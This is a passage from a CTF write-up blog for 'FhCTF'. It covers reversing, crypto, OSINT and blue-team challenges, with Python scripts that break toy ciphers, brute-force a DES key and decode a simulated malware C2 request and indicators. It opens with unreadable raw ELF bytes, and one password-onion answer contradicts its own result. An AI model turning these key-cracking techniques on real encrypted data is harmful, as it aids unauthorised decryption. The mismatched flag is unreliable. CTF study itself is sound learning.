_ZSt4cerr@GLIBCXX_3.4 __isoc23_strtol@GLIBC_2.38  .symtab .strtab .shstrtab .interp .note.gnu.property .note.gnu.build-id .note.ABI-tag .gnu.hash .dynsym .dynstr .gnu.version .gnu.version_r .rela.dyn .rela.plt .init .plt.got .plt.sec .text .fini .rodata .eh_frame_hdr .eh_frame .init_array .fini_array .dynamic .data .bss .comment                                                                                                                            #              8      8      0                              6              h      h      $                              I              ?      ?                                     W   ?o       ?      ?      8                             a             ?      ?                                 i             ?      ?      /                             q   o       (      (      ,                            ~   ?o       X      X      ?                             ?             ?      ?                                  ?      B       
      
      ?                           ?                                                         ?                           ?                             ?             ?      ?                                   ?             ?      ?      ?                             ?                         ?                             ?                         
                              ?                             c                              ?             d       d       \                              ?             ?      ?      L                             ?             X=      X-                                   ?             `=      `-                                   ?             h=      h-                                   ?             h?      h/      ?                                          @       0                                                @@      0      X              @                    0               0      +                                                   @0      p     
```

 
We are given the ELF binary decrypt and the encrypted file encrypted_flag; we need to reverse-engineer the decryption logic and write a Python script to get the flag. Using strings and function symbols, we identify the key algorithms, including generateSeed, getNextKey, rotateRight, etc.

- Static analysis

Running strings decrypt shows that the program reads an input/output file, using fopen, fgets, fputc, and depends on libstdc++ and libc symbols such as __stack_chk_fail and __libc_start_main. The symbol table reveals the core functions:

- generateSeed: generates the initial seed from the password using the hash seed = seed * 31 + ch, modulo 0xFFFFFFFF.
- getNextKey: an LCG pseudo-random generator, with the formula (seed * 0x41C64E6D + 0x3039) & 0x7FFFFFFF, key = seed % 255.
- rotateRight: right rotation, rotate_right(byte, 3).
- main: reads the hex string, and for each byte performs rotate → update seed → XOR key → seed += original byte.

The ELF fragment shows the hex data "2781ACE7A1534E1231F7B84AD05565FEFB484A86E6ECD5C76686276A57658F79686098C6A5F0593D395543ABFF118410B2F02CF61FA5" and the password hint "I_just_afraid_someday_i_will_forget_the_password".

- Logic restoration

The decryption flow processes each byte independently:

1. Parse the hex into byte b.
2. b_rot = rotate_right(b, 3), that is (b >> 3) | (b << 5) & 0xFF.
3. seed = getNextKey(seed).
4. key = seed % 255.
5. plaintext_byte = b_rot ^ key.
6. seed = (seed + b) & 0xFFFFFFFF (note that it adds the original b, not the rotated one).

Unlike common stream ciphers, the seed update depends on the original ciphertext, forming a dependency chain

- Decryption script

```python
hexline = ("2781ACE7A1534E1231F7B84AD05565FEFB484A86E6ECD5C76686276A57658F7"
           "9686098C6A5F0593D395543ABFF118410B2F02CF61FA5")
password = "I_just_afraid_someday_i_will_forget_the_password"

def generate_seed(s: str) -> int:
    seed = 0
    for ch in s.encode():
        seed = (seed * 31 + ch) & 0xFFFFFFFF
    return seed

def get_next_key(seed: int) -> int:
    return (seed * 0x41C64E6D + 0x3039) & 0x7FFFFFFF

def rotate_right(byte: int, n: int) -> int:
    return ((byte >> n) | ((byte << (8 - n)) & 0xFF)) & 0xFF

seed = generate_seed(password)
out = bytearray()

for i in range(0, len(hexline), 2):
    b = int(hexline[i:i+2], 16)
    b_rot = rotate_right(b, 3)
    seed = get_next_key(seed)
    key = seed % 255
    out.append(b_rot ^ key)
    seed = (seed + b) & 0xFFFFFFFF

print(out.decode()) 
```
```
FhCTF{Why_not_use_std::string_instead_of_char_arrays?}
```

## Crypto

### The Secure Encryption

This challenge shows why the ECB encryption mode is not suitable for image data.

- Encryption mechanism analysis
![image](/assets/blog/originals/FhCTF/29.webp)

The challenge uses a script to convert the flag into a BMP image file and then encrypts it with AES-256-ECB. Notably, the encryption key is taken directly from the hex representation of the flag. Because OpenSSL's `enc` command automatically pads the key with zero bytes up to 32 bytes when it is too short, the key used in the actual encryption is predictable.

- Attack vector

ECB's most fatal weakness is that identical plaintext blocks always produce identical ciphertext blocks. When the encrypted object is structured data (such as an image), this property directly exposes the spatial distribution pattern of the data.

- Decryption steps

Since the image format is a 1000×100 pixel 32-bit BMP, each pixel takes 4 bytes, for a total of 400,000 bytes. AES encrypts in 16-byte blocks, which in the image corresponds to every 4 pixels forming a group.

Rebuild the image with the following steps:

- Read the encrypted file and split it into 16-byte blocks
- Skip the first 138 bytes taken by the BMP header (about 9 blocks)
- Treat each encrypted block as one color unit
- Rearrange into a 250×100 block array (1000÷4=250)
- Assign different colors to different ciphertext blocks for visualization

Because the pixel values of the text area and the background area differ, they produce completely different ciphertext blocks after encryption. With color mapping, the outline of the text shows up clearly, and we can read the flag directly.
```python
import os
from PIL import Image
from collections import Counter

# Settings
ENC_FILE = "flag.enc"
OUTPUT_DIR = "results"
MIN_WIDTH = 200  # adjust the range based on experience or testing
MAX_WIDTH = 300

def solve():
    # 1. Read the encrypted file
    with open(ENC_FILE, 'rb') as f:
        content = f.read()

    # 2. Split into blocks (AES Block Size = 16 bytes)
    block_size = 16
    blocks = [content[i:i+block_size] for i in range(0, len(content), block_size)]
    
    # 3. Find the background (the most frequent block)
    counts = Counter(blocks)
    most_common_block = counts.most_common(1)[0][0]
    
    # 4. Convert to a 0/1 map (1=background, 0=text)
    pixel_map = [1 if b == most_common_block else 0 for b in blocks]
    
    if not os.path.exists(OUTPUT_DIR):
        os.makedirs(OUTPUT_DIR)

    # 5. Brute-force the width and draw
    print(f"[*] Generating images from width {MIN_WIDTH} to {MAX_WIDTH}...")
    for width in range(MIN_WIDTH, MAX_WIDTH + 1):
        height = len(pixel_map) // width + 1
        img = Image.new('1', (width, height), 1)
        pixels = img.load()
        
        idx = 0
        try:
            for y in range(height):
                for x in range(width):
                    if idx < len(pixel_map):
                        # if it's not background (0), draw a black dot
                        if pixel_map[idx] == 0:
                            pixels[x, y] = 0 
                        idx += 1
        except:
            pass
            
        img.save(f"{OUTPUT_DIR}/width_{width}.webp")

if __name__ == "__main__":
    solve()

```
![image](/assets/blog/originals/FhCTF/30.webp)



We can see it's flipped: `FhCTF{3C13_m0d3_1s_z0_S3cur17y_}`

![image](/assets/blog/originals/FhCTF/31.webp)
```
FhCTF{3C13_m0d3_1s_z0_S3cur17y_}
```

### Encode By Py 😘
![image](/assets/blog/originals/FhCTF/32.webp)

The core of this challenge is that the "homemade Emoji encryption" is really just a reversible shift encoding, combined with a predictable key cycle and lots of repeated samples, so the overall security is very weak.

- Overall flow


    - On startup the program loads a key string `ENC_SECRET`, whose default value is `Hi_S3cL157_xato-net`, and then reads the content of `flag.txt` as the plaintext.  
    - The main logic is in `encrypt_bytes`, which processes the input byte by byte, turns each byte into the corresponding Emoji, and finally writes the result to `flag.enc`.  
    - The encoding uses a fixed base (`BASE = 0x1F600`) and range (`RANGE = 0x4E`), so the results all fall inside a small range of Emoji codepoints.

- Emoji encoding of a single byte

    - For each plaintext byte `byte`, first compute the key position `idx` corresponding to the current index `i`, shift using `ENC_SECRET[idx]`, then combine with XOR to produce an offset `enc_shift`.  
    - The value actually output is  
$$
      enc\_byte = ((byte + (enc\_shift \oplus RANGE)) \bmod RANGE) + BASE
$$
      If it falls in a certain reserved range, `ALTERNATIVE` is subtracted as a correction, making sure the final result is a valid UTF-8 Emoji.  
    - Certain special bytes (such as newline) are not converted to Emoji but "output as-is", and they drive the length-related counter variables, which affect the later computation of `idx`.

- Index cycling and behavior analysis

    - The key position is not simply `i % len(ENC_SECRET)`, but `i % ((len_num * len_times) if len_num > 0 else 1)`, where `len_num` and `len_times` only get updated when a specific byte is encountered (in fact the "if byte == some value then output as-is" condition).  
    - This means the whole encryption process is "segmented": every time that special control character (such as newline) is encountered, the cycle length is reset or changed, so every line has a different key index pattern.  
    - The first large run of repeated emoji such as `✅😢🙈😴` in the file is actually the same plaintext byte appearing over and over so that the corresponding key position repeats, which makes a great sample for an attacker to observe the key.

- Designing the decryption logic in reverse

    - To recover the plaintext, the first step is to turn each Emoji back into a Unicode codepoint; if it was "moved to the alternative range", add `ALTERNATIVE` back, then subtract `BASE`, which gives the original encrypted value "before the modulo RANGE".  
    - Next, using the same key byte and shift rule, work (enc_byte−BASE)modRANGE
      back to bytemodRANGE.
      Because the computation includes `% RANGE`, in theory we can only recover the "plaintext modulo value in 0..77", but for this challenge the flag is mapped into a limited character set (ASCII art), so that much information is enough to recognize it.  
    - In practice:  
      - Recover the `enc_shift` for each position.  
      - Use the encryption formula in reverse to solve for the original byte's value in `0..77`.  
      - Map these values onto a table of visible characters (for example ASCII characters in a fixed order) to get readable content.

- Recovering the key from repeated lines

    - The first line given by the challenge is a long, perfectly regular repeating emoji pattern, which essentially corresponds to a single plaintext character (such as a space or some fixed symbol), amounting to "a large amount of repeated known plaintext".  
    - For each repeated position, we know:  
      - The same plaintext byte `byte`.  
      - The codepoint of the corresponding emoji (that is, `enc_byte`).  
      - `BASE` and `RANGE` are constants.  
    - So we can directly solve for `ENC_SECRET[idx]` in the equation, recover each byte of the key position by position, and finally get a key of length 12:  
      `[49, 57, 49, 35, 19, 44, 42, 37, 41, 23, 22, 21]`
      and confirm that this set of key values repeats periodically throughout the ciphertext.  
    - With the complete key, we can apply the inverse operation above to each emoji and convert the whole `flag.enc` back into a "mod 78 plaintext" sequence.

- Recovering the ASCII art and the flag

    - What we get after decoding is not a single-line flag, but a large piece of ASCII art made of visible characters, in a style consistent with FIGlet output.  
    - Print the recovered character array following the original line breaks, and you can see a big lettering with something like `flag{...}` embedded in it.  
    - Convert this ASCII art into an image, or just view it in a terminal with a monospaced font, and the real flag can be recognized with the naked eye. The whole process only used:  
      - The reversibility of the algorithm.  
      - Highly repeated known-plaintext lines.  
      - The shrunken modular space caused by the limited character set. This also shows that "Emoji + bit operations" doesn't automatically bring any extra security; it's just another classical cipher in a new skin.  

        ```python
        from pathlib import Path
        from PIL import Image, ImageDraw, ImageFont

        # Constant definitions
        BASE = 0x1F600
        RANGE = 0x4E
        ALTERNATIVE = 0x1CEFE
        KEY = [49, 57, 49, 35, 19, 44, 42, 37, 41, 23, 22, 21]

        # Build the value-to-character mapping table
        VAL_TO_CHAR = {
            14: "\\",
            18: "`",
            32: " ",
            33: "!",
            39: "'",
            40: "(",
            41: ")",
            44: ",",
            45: "-",
            46: ".",
            47: "/",
            58: ":",
            60: "<",
        }


        def parse_encrypted_file(file_path):
            """Read and parse the encrypted emoji file"""
            raw_data = Path(file_path).read_bytes()
            text = raw_data.decode("utf-8")

            tokens = []
            for char in text:
                if char == "\n":
                    tokens.append(("newline", 10))
                else:
                    codepoint = ord(char)
                    if codepoint < BASE:
                        codepoint += ALTERNATIVE
                    tokens.append(("char", codepoint - BASE))

            return tokens


        def build_index_sequence(tokens):
            """Build the index sequence used for decryption"""
            line_length = 0
            line_count = 0
            index_list = []

            for i, (token_type, _) in enumerate(tokens):
                idx = i % (line_length * line_count) if line_length > 0 else 0
                index_list.append(idx)

                if token_type == "newline":
                    if line_length == 0:
                        line_length = i + 1
                    line_count += 1

            return index_list


        def decrypt_tokens(tokens, index_list):
            """Decrypt the token sequence"""
            length = len(tokens)
            plaintext_mod = []

            for i, (token_type, value) in enumerate(tokens):
                if token_type == "newline":
                    plaintext_mod.append(10)
                    continue

                key_value = KEY[index_list[i] % len(KEY)]
                shift = (length - i) % 4
                decrypted_value = (value - (key_value << shift)) % RANGE
                plaintext_mod.append(decrypted_value)

            return plaintext_mod


        def convert_to_ascii_art(plaintext_mod):
            """Convert the decrypted values into ASCII art characters"""
            ascii_chars = []
            for value in plaintext_mod:
                if value == 10:
                    ascii_chars.append("\n")
                else:
                    ascii_chars.append(VAL_TO_CHAR.get(value, "?"))

            return "".join(ascii_chars)


        def render_ascii_art_to_image(ascii_text, output_path, font_size=16):
            """Render the ASCII art into an image"""
            lines = ascii_text.splitlines()

            # Try to load a font
            try:
                font = ImageFont.truetype("consola.ttf", font_size)
            except Exception:
                try:
                    font = ImageFont.truetype("Courier New.ttf", font_size)
                except Exception:
                    font = ImageFont.load_default()

            # Compute the image size
            max_line_length = max(len(line) for line in lines) if lines else 0
            char_width = font.getbbox("A")[2]
            line_height = font.getbbox("A")[3] + 2

            image_width = max_line_length * char_width + 10
            image_height = line_height * len(lines) + 10

            # Create the image and draw the text
            img = Image.new("RGB", (image_width, image_height), "white")
            draw = ImageDraw.Draw(img)

            y_position = 5
            for line in lines:
                draw.text((5, y_position), line, fill="black", font=font)
                y_position += line_height

            # Save the image
            img.save(output_path)
            return output_path


        def main():
            """Main program flow"""
            input_file = Path(r"C:\Users\zenge\Downloads\files (6)\flag.enc")
            output_file = Path(r"C:\Users\zenge\Downloads\files (6)\ascii_art.webp")

            # Step 1: parse the encrypted file
            print("Parsing the encrypted file...")
            tokens = parse_encrypted_file(input_file)

            # Step 2: build the index sequence
            print("Building the index sequence...")
            index_list = build_index_sequence(tokens)

            # Step 3: decrypt
            print("Decrypting...")
            plaintext_mod = decrypt_tokens(tokens, index_list)

            # Step 4: convert to ASCII art
            print("Converting to ASCII art...")
            ascii_art = convert_to_ascii_art(plaintext_mod)

            # Step 5: render into an image
            print("Rendering the image...")
            result_path = render_ascii_art_to_image(ascii_art, output_file)

            print(f"Done! Image saved to: {result_path}")
            print("\nASCII art preview:")
            print(ascii_art[:500] + "..." if len(ascii_art) > 500 else ascii_art)


        if __name__ == "__main__":
            main()
        ```
![image](/assets/blog/originals/FhCTF/33.webp)

```
FhCTF{S1mpl3_FL46_We4k_P4ss}
```

### DES Lv.1 - The Old Captain's Treasure
- Part 1: JPEG Height Repair (Image Forensics)

    - Challenge analysis

        **Target file**: `treasuremap.webp`  
        **Symptom**: the bottom of the image is cut off, so the full content can't be seen  
        **Cause**: the height value in the JPEG file's hex header was maliciously modified, so the browser only renders the upper half and the key information at the bottom is hidden[1]

    - Core principle

        The JPEG file format uses the SOF (Start of Frame) block to store the image size:

        **SOF marker**: `FF C0` (Baseline DCT) or `FF C2` (Progressive DCT)  
        **Structure**: `[FF C0] [length (2 bytes)] [precision (1 byte)] [height (2 bytes)] [width (2 bytes)]`  
        **Byte order**: Big-Endian

        When the height is deliberately made smaller, image viewers ignore the pixel data beyond that height, but the data is still fully preserved in the file. As long as the height value is restored or increased, the hidden content shows up

    - Script

        A. Read and search for SOF markers

        ```python
        import re
        import struct

        with open("treasuremap.webp", "rb") as f:
            data = bytearray(f.read())

        # Search for all SOF markers (FF C0 or FF C2)
        matches = [m.start() for m in re.finditer(b'\xff[\xc0\xc2]', data)]
        ```

        This step finds the positions of all headers that define the image size. Since a JPEG may contain a thumbnail, there may be multiple SOF blocks `

        B. Lock onto the main image

        ```python
        max_width = 0
        target_idx = -1

        for sof_pos in matches:
            # Skip the marker itself (2 bytes), the length field (2 bytes) and the precision (1 byte)
            h_idx = sof_pos + 5  # height position
            w_idx = sof_pos + 7  # width position

            h = struct.unpack(">H", data[h_idx:h_idx+2])[0]
            w = struct.unpack(">H", data[w_idx:w_idx+2])[0]

            if w > max_width:  # find the block with the largest width
                max_width = w
                target_idx = h_idx
        ```

        `>H` means Big-Endian Unsigned Short, which matches the JPEG specification. The main image usually has the largest width

        C. Modify the height and save

        ```python
        new_height = 2000  # set to a sufficiently large height
        data[target_idx:target_idx+2] = struct.pack(">H", new_height)

        with open("treasuremap_fixed.jpg", "wb") as f:
            f.write(data)
        ```

        After a successful repair, opening the image shows the hidden information at the bottom, including:
        - A hint about the `plaintext.enc` file
        - A partial Key hint: `r5K9`

        ![{6ED9B10C-BFBE-4518-B8C4-EF7B5ABA8D9F}](/assets/blog/originals/FhCTF/34.webp)
- Part 2: DES Key Brute-Force (Cryptography)

    - Challenge background

        **Encryption algorithm**: DES (Data Encryption Standard)  
        **Input file**: `plaintext.enc` (hex-encoded ciphertext)  
        **Known information**:
        - Challenge hint: "**The Data** can help you decrypt faster"
        - Red text at the bottom right of the map: `key part: r5K9`

    - Determining the encryption mode

        Check the characteristics of `plaintext.enc`:
        1. The hex string has an even length → can be converted to bytes
        2. The length after conversion is a multiple of 8 → matches the DES block size

        Since the challenge doesn't provide an IV (Initialization Vector), and this is an entry-level CTF challenge, we guess it uses **DES-ECB mode**. [3]

        **ECB properties**:
        - No IV needed
        - Each block is encrypted/decrypted independently
        - Identical plaintext blocks produce identical ciphertext blocks[3]

    - Key structure analysis

        A DES key is always **8 bytes**.  
        The first 4 bytes are known: `r5K9`  
        The last 4 bytes are unknown: need brute force

        **Character set**: upper and lower case English letters + digits = 62 characters  
        **Combinations**: 62^4 = 14,776,336 possibilities

- Speed-up strategy

    The challenge hint "The Data can help you decrypt faster" means:
    - There's no need to decrypt the whole file
    - Decrypting only the **first block (8 bytes)** is enough to verify whether the key is correct
    - It uses the idea of a Known-Plaintext Attack

- Solve script

    Brute-force version

    ```python
    import binascii
    import itertools
    import string
    from Crypto.Cipher import DES

    # Read the hex ciphertext
    with open("plaintext.enc", "rb") as f:
        ct_hex = f.read().strip()
    ct = binascii.unhexlify(ct_hex)

    prefix = b"r5K9"
    charset = (string.ascii_letters + string.digits).encode()
    ct0 = ct[:8]  # only take the first block

    def is_printable(bs: bytes) -> bool:
        return all(32 <= b < 127 or b in (10, 13, 9) for b in bs)

    found = None
    for suf in itertools.product(charset, repeat=4):
        key = prefix + bytes(suf)
        cipher = DES.new(key, DES.MODE_ECB)
        pt0 = cipher.decrypt(ct0)

        if is_printable(pt0) and pt0.startswith(b"Here is"):
            found = key
            print(f"[+] Key found: {key.decode(errors='ignore')}")
            break

    if not found:
        print("[-] Key not found")
        exit()

    # Decrypt the whole file with the key we found
    cipher = DES.new(found, DES.MODE_ECB)
    pt = cipher.decrypt(ct)

    # Remove PKCS7 padding
    pad = pt[-1]
    if 1 <= pad <= 8 and pt.endswith(bytes([pad]) * pad):
        pt = pt[:-pad]

    with open("plaintext.dec.txt", "wb") as f:
        f.write(pt)
    ```

    **Result**:
    ```
    [+] Key found: r5K9zXxv
    ```

    Direct decryption version

    If the full key is known, we can decrypt directly:

    ```python
    from Crypto.Cipher import DES
    import binascii

    with open("plaintext.enc", "rb") as f:
        data = binascii.unhexlify(f.read().strip())

    key = b"r5K9zXxv"
    cipher = DES.new(key, DES.MODE_ECB)
    plain = cipher.decrypt(data)

    # Remove padding
    pad = plain[-1]
    if 1 <= pad <= 8 and plain.endswith(bytes([pad]) * pad):
        plain = plain[:-pad]

    with open("plaintext.dec.txt", "wb") as f:
        f.write(plain)
    ```

    - Result

    The content of `plaintext.dec.txt` after successful decryption:

    ```
    Here is your reward for finding the right key:
    FhCTF{D0n7_c0un7_7h3_d4y5_m4k3_7h3_d4y5_c0un7}
    ```
```
FhCTF{D0n7_c0un7_7h3_d4y5_m4k3_7h3_d4y5_c0un7}
```

### DES Lv.2 – Revisiting the Old Captain's Treasure (Write-up)

- Challenge description and clue summary

    Challenge hints:

    * There is a piece of encrypted data (`plaintext.enc`)
    * The key from the previous challenge was `r5K9zXxv`
    * The map also has `r5K9` and `A.D.1688`
    * And it explicitly hints that **"The Data." can help you decrypt faster**

    Goal: decrypt the ciphertext and find the GPS coordinates or the Flag.

- Initial analysis: ciphertext format and DES characteristics

    After getting `plaintext.enc`, first determine its format:

    * The file content looks like a long string of **hex characters** (`0-9a-f`)
    * So we need `bytes.fromhex(...)` first to get the real ciphertext bytes
    * DES block size = 8 bytes, so the ciphertext length should be a multiple of 8 (used to check that the data makes sense)

    The corresponding handling in the program:

    ```python
    with open("plaintext.enc", "rb") as f:
        ct = bytes.fromhex(f.read().decode("ascii").strip())
    ```

- Attack strategy: guess the mode/IV + brute-force the key structure

    The common pitfall in DES challenges isn't only the key, but also:

    * The mode could be ECB / CBC / CFB / OFB…
    * CBC needs an IV, and the IV could be:

      * A fixed value (all zeros)
      * Supplied by a hint string (such as `"The Data"`)
      * Placed directly in the first 8 bytes of the ciphertext (`IV || CIPHERTEXT`)
    * The key may not be the `r5K9????` you expect, it could also be `????r5K9`

    So this solution takes the following approach:

    - (A) Test several encryption scenarios (schemes) at once

        `try_dump()` tests the four most common combinations in one go:

        1. CBC + IV = `"The Data"`
        2. CBC + IV = `00...00`
        3. CBC + IV = `ct[:8]` (the common `IV||C` format)
        4. ECB (no IV needed)

        ```python
        schemes = [
            ("CBC_IV_TheData", DES.MODE_CBC, b"The Data", ct),
            ("CBC_IV_zeros",   DES.MODE_CBC, b"\x00"*8,  ct),
            ("CBC_IV_prefix",  DES.MODE_CBC, ct[:8],     ct[8:]),
            ("ECB",            DES.MODE_ECB, None,       ct),
        ]
        ```


    - (B) Test several key structures at once

        Since the map has `r5K9`, and the previous challenge's full key has `zXxv` (`r5K9zXxv`), we assume the key may consist of a fixed 4 characters + 4 characters to brute-force.

        Test two bases (you can extend this yourself):

        * `base = b"r5K9"`
        * `base = b"zXxv"`

        and for each base test two arrangements:

        * `base + suf`  → `r5K9????`
        * `suf + base`  → `????r5K9`

        ```python
        bases = [b"r5K9", b"zXxv"]

        keys = [
            base + suf,
            suf + base,
        ]
        ```


- Brute-force range (charset / keyspace)

    The suffix uses a common set of visible characters:

    * `a-zA-Z0-9` plus some common symbols `_ - ! @ # .`
    * Purpose: cover the key styles commonly used in CTFs, while avoiding stuffing in all printable characters at once and letting the running time get out of control

    ```python
    charset = (string.ascii_letters + string.digits + "_-!@#.").encode()
    ```

    The brute-force keyspace is about:

    * charset length ≈ 67
    * 4-character suffix → `67^4 ≈ 20,151,121`

- Quickly deciding whether we got it right (avoid decrypting the whole text for every key)

    The slowest part of brute force isn't "trying keys" but "decrypting the full ciphertext for every key".
    So this solution uses a **quick filter**:

    - (A) Only decrypt the first 64 bytes as the head for the check

    ```python
    head = DES.new(key8, mode, iv=iv).decrypt(body[:64])
    ```

    - (B) Check whether the head looks like the answer

    Using two conditions:

    1. **GPS regex hit**
    2. **High ratio of printable characters**

    -  GPS regex

        Match common decimal coordinate formats:

        * `25.0330,121.5654`
        * `-33.86 151.21`

        ```python
        gps_pat = re.compile(rb'[-+]?\d{1,3}\.\d{3,}\s*[, ]\s*[-+]?\d{1,3}\.\d{3,}')
        ```

    - Printable ratio

        ```python
        def printable_ratio(b: bytes) -> float:
            good = sum(1 for x in b if x in b"\n\r\t" or 32 <= x <= 126)
            return good / len(b)
        ```

        Only when `gps_pat.search(head)` hits or `printable_ratio(head) > 0.92` does it decrypt the full text.


    - How to find the Flag

        If the challenge puts the Flag directly in the plaintext, the program also searches for it with a regex:

        ```python
        flag_pat = re.compile(rb'FhCTF\{[^}]{1,100}\}', re.I)
        ```


-  7. How to run (Windows / PowerShell)

    - Install the package

    ```powershell
    python -m pip install pycryptodome
    ```

    - Run

    ```powershell
    python slove.py
    ```


- 8. Wait, wait, then read the successful output (probably a long wait

When a candidate key is found, the program prints:

* The key and scheme that hit
* The first 200 bytes of the head
* The GPS / Flag, if any
* And the first 500 bytes of the plaintext

The output is as follows:

```
*] brute forcing key structures...

[+] HIT! key=b'r5K9bB2x'  scheme=CBC_IV_TheData
[+] head: b'b4NKr3W8 Encryption Standard (DES) is a symmetric-key block ciph'
[+] FLAG: b'FhCTF{23.257735309160896_119.66758643893687}'
b'b4NKr3W8 Encryption Standard (DES) is a symmetric-key block cipher that operates on fixed-size blocks of data. DES processes data in 64-bit (8-byte) blocks and uses a 64-bit key, of which 56 bits are effective key material and the remaining 8 bits are used for parity checking. Because DES encrypts only one block at a time, it must be combined with a mode of operation to securely encrypt data longer than a single block.\r\n\r\nOne widely used mode is Cipher Block Chaining (CBC). In DES-CBC mode, each'
```
```
FhCTF{23.257735309160896_119.66758643893687}
```

### The Admin's Password Onion

3 levels

1. Level 1 gives an `md5 hash`; looking it up with an online tool gives `qwerty`
2. Level 2 is a `SHA-1`, but with a bit of psychic guessing, we can guess the answer is `admin`
3. Level 3 just needs the `base64` converted to text, giving `FsCTF{Happy Day}`

And finally we can get the flag 
```
FhCTF{CrYpt0_W3b_M4st3r_2025}
```


## OSINT
### Art Work
Given an image:
![image](/assets/blog/originals/FhCTF/35.webp)
A reverse image search shows that a work called "風之籽" (Seeds of the Wind) was exhibited from 111.11.04 to 112.02.05 (ROC calendar) at the "2022 屏東落山風藝術季" (2022 Pingtung Luoshan Wind Art Festival)
```
FhCTF{屏東縣_落山風藝術季_1111104-1120205}
```
### Trace the Landmark
Three images are given
![photo-1](/assets/blog/originals/FhCTF/36.webp)
![photo-2](/assets/blog/originals/FhCTF/37.webp)
![photo-3](/assets/blog/originals/FhCTF/38.webp)
Using the third image for a reverse image search, I found the building **Piazza della Rotonda**
![image](/assets/blog/originals/FhCTF/39.webp)
After arranging it as the challenge hint says, we get:
```
FhCTF{Piazza_della_Rotonda_00186_Roma_RM_Italy}
```

### Island 1
Given this image
![land-1](/assets/blog/originals/FhCTF/40.webp)
Even with the mosaic, we can still roughly tell it's "新_廟口餐廳" (Xin_Miaokou Restaurant)
After searching on Google:
![image](/assets/blog/originals/FhCTF/41.webp)
After finding the restaurant, I went through the menu and the dishes in the picture one by one, brute-force style
![37077136260_d855810352_c](/assets/blog/originals/FhCTF/42.webp)
The final answer is the dish right in the center of the original image, the **炒千佛手** (stir-fried "thousand Buddha hands")
```
FhCTF{新大廟口活海鮮_炒千佛手}
```


### The FH Gift
At the start there is a `malware_sample.eml`; opening it, we find:

![image](/assets/blog/originals/FhCTF/43.webp)

The salary_adjustment.docx file is actually not a Word document, but a disguised ZIP archive. By checking the file's magic number (the first few bytes), we can see it starts with PK\x03\x04, which is the signature of a ZIP file.

![image](/assets/blog/originals/FhCTF/44.webp)

```
FhCTF{M1M3_Typ3s_C4n_B3_D3c3pt1v3}
```

### Commercial Break 1
It gave the following image:
![exhibition](/assets/blog/originals/FhCTF/45.webp)

Drop it into https://www.metadata2go.com/ and we get the following data:
![image](/assets/blog/originals/FhCTF/46.webp)

Then its description is a website.
Clicking it pops up a prompt that takes you to the exhibition website; press OK and it jumps over


![2026-01-03_14.35.58](/assets/blog/originals/FhCTF/47.webp)

You can see https://github.com/tschool-students/tschool-students.github.io

We can tell it's the "臺北市數位實驗高級中等學校學習分享會" (Taipei Digital Experimental Senior High School T-School Students Learning Showcase)

![image](/assets/blog/originals/FhCTF/48.webp)

2026.1.18 9:00 - 16:00~1.19 9:00 - 16:00 converted to ISO 8601 format is
`2026-01-18T09:00_2026-01-19T16:00`

```
FhCTF{T-SCHOOL_STUDENTS_EXPO'26_2026-01-18T09:00_2026-01-19T16:00}
```

### Commercial Break 2

From `Commercial Break 1`, we can learn from the event's official website that the venue is at `No. 110, Jilin Road, Zhongshan District, Taipei City`

We put the address into a Google Maps search, then copied the coordinates and pasted them here:

![Screenshot 2026-01-05 00.25.06](/assets/blog/originals/FhCTF/49.webp)


### Lithium exploration
![SalardeUyuni](/assets/blog/originals/FhCTF/50.webp)

Threw it at an AI

Country: Bolivia
Lake (salt flat): Salar de Uyuni
Mineral produced: Lithium

It was originally wrong,
but after the challenge was changed it became correct, which is pretty amazing

```
FhCTF{Bolivia_SalardeUyuni_Lithium}
```

### SRL
Given the following image
![SRL](/assets/blog/originals/FhCTF/51.webp)
We can see on the right is the Taipei Dome, with the Sun Yat-sen Memorial Hall and Taipei 101 in the background
So we can deduce that we are here:
![image](/assets/blog/originals/FhCTF/52.webp)

### Island 2
```
In the late Qing and early Republic era, people knew little about leprosy. To keep patients from spreading the disease, they were sent to Jiangong Islet (建功嶼) to fend for themselves, so this island was called "Leprosy Reef" (痲瘋礁). Once isolated on the island, patients could only gaze at the main island of Kinmen from afar and could not go home.
``` 
by Google AI search
![image](/assets/blog/originals/FhCTF/53.webp)
![image](/assets/blog/originals/FhCTF/54.webp)

### Beautiful Dome 1

```text
Please do some psychic guessing
```

![image](/assets/blog/originals/FhCTF/55.webp)

### Beautiful Dome 2

A simple search for `免費船班 土耳其` (free boat tour Turkey) leads us to this Turkish Airlines page:

https://www.turkishairlines.com/zh-tw/flights/fly-different/touristanbul/

![Screenshot 2026-01-05 00.40.35](/assets/blog/originals/FhCTF/56.webp)

Looking at Google Maps, we can see that our destination is right near the Bosphorus Strait, so we can verify this is the right direction.

We have this information: `T06 18:30-23:00
Bosphorus Strait Tour (operates from April 1 to October 31)`

Do some psychic guessing to turn the format into the flag

```
FhCTF{1830-2300_0401-1031}
```

### The Rider Without a Helmet
![rider_without_helmet](/assets/blog/originals/FhCTF/57.webp)

A simple online image search tells us the brand and model; try each one and we can pin down the answer.
![image](/assets/blog/originals/FhCTF/58.webp)

```
FhCTF{2014_Kymco_Many50}
```


### EXIF "Shooting Coordinates"

The file given for this challenge had a small problem, but it's just a matter of assembling the photo's latitude and longitude from the exif and doing a bit of psychic guessing.


## Blue team
### The Big Order
1. An encrypted hex string: `775a20657e725a206725250925317172587b3774750d2132747f5a2631752251`
2. A hex dump of a network packet, showing an HTTP POST request

Examining the provided packet content, we can observe the following key information:

```
POST /api/v1/config HTTP/1.1
Host: 45.33.22.11
User-Agent: C2-Client/1.0
X-Auth-Token: FhCTF
Content-Type: application/x-binary

Target_ID: 775a20657e725a206725250925317172587b3774750d2132747f5a2631752251
```
From the `X-Auth-Token: FhCTF` field in the packet, we can infer that `FhCTF` is very likely the key used to encrypt the Target_ID.

- Use Python to XOR-decrypt the hex string:

```python
import binascii

hex_string = "775a20657e725a206725250925317172587b3774750d2132747f5a2631752251"
key = "FhCTF"

hex_bytes = bytes.fromhex(hex_string)
result = bytearray()
key_bytes = key.encode('ascii')

for i, byte in enumerate(hex_bytes):
    result.append(byte ^ key_bytes[i % len(key_bytes)])

print(result.decode('ascii'))

```

Submit the decrypted MD5 hash `12c1842c3ccafe7408c23ebf292ee3d9` to VirusTotal for a lookup.
![image](/assets/blog/originals/FhCTF/59.webp)
In VirusTotal's analysis report, we can find the malware's C2 communication target:
- **C2 server**: `http://171.22.28.221/5c06c05b7b34e8e6.php`

```
FhCTF{http://171.22.28.221/5c06c05b7b34e8e6.php}
```

### 🧩 User’s Bad Day
The clue given is a packet capture, and we are asked to find three key pieces of information from it: the hostname, the account name and the filename, and finally assemble the Flag in the specified format.



- Hostname in the DNS query

    At the very beginning of the capture we can see a DNS packet, with content like:

